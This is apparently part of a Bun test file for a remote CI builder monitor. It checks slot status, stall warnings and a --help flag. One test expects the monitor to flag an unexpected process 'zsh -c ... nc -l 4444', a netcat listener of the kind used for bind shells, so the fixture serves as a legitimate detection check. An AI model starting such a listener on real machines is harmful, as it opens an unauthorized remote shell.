  expect(first.slots.map((s) => [s.name, s.busy, s.sha.slice(0, 8), s.run?.who, s.run?.last, s.jobs.map((j) => [j.pid, j.dir, j.cmd])])).toEqual([
    ["slot-1", true, "1a2b3c4d", "pixel", "(pass) deals > saves", [[101, "apps/qcrm", "bun test test"]]],
    ["slot-2", false, "ffffffff", undefined, undefined, []],
  ]);
  expect(first.shot.waiting.map((w) => w.who)).toEqual(["byte"]);
  expect(first.odd.map((o) => [o.pid, o.secs])).toEqual([[104, 86_403]]);
  expect(events(undefined, first)).toEqual(["start slot-1 pixel 1a2b3c4d: suites: qcrm", expect.stringMatching(/^UNEXPECTED pid 104: zsh -c .*nc -l 4444$/)]);

  old("locks/slot-1", 4 * 60_000);
  await Bun.write(`${dir}/runs/done/9-slot-1.json`, JSON.stringify({ who: "byte", cmd: "suites: eqosys", started: 9, ended: 3_009, code: 1 }));
  const second = await read();
  expect(events(first, second)).toEqual([expect.stringMatching(/^STALLED slot-1 pixel: no heartbeat for 4m/), "finish fail 1 byte in 3s: suites: eqosys"]);
});

// #7001: --help and -h print the usage at the top of remote-ci.ts and exit 0; nothing goes to the builder.
test.each(["--help", "-h"])("bun run builder %s prints the usage", async (flag) => {
  const dir = mkdtempSync(`${tmpdir()}/remote-ci-help-`);
  const ssh = `${dir}/ssh`;
  await Bun.write(ssh, `#!/bin/sh\ntouch ${dir}/called\n`);
  chmodSync(ssh, 0o755);
  const run = Bun.spawn(["bun", `${import.meta.dir}/remote-ci.ts`, flag], {
    stdout: "pipe", stderr: "pipe", env: { ...process.env, BUILDER_HOST: "max", BUILDER_SSH: ssh, RUSTYBUNS_HOME: `${dir}/rb` },
  });
  const out = await new Response(run.stdout).text();
  expect(await run.exited).toBe(0);
  expect(out).toContain("bun run builder run <dir> <cmd...>");
  expect(await Bun.file(`${dir}/called`).exists()).toBe(false);
});
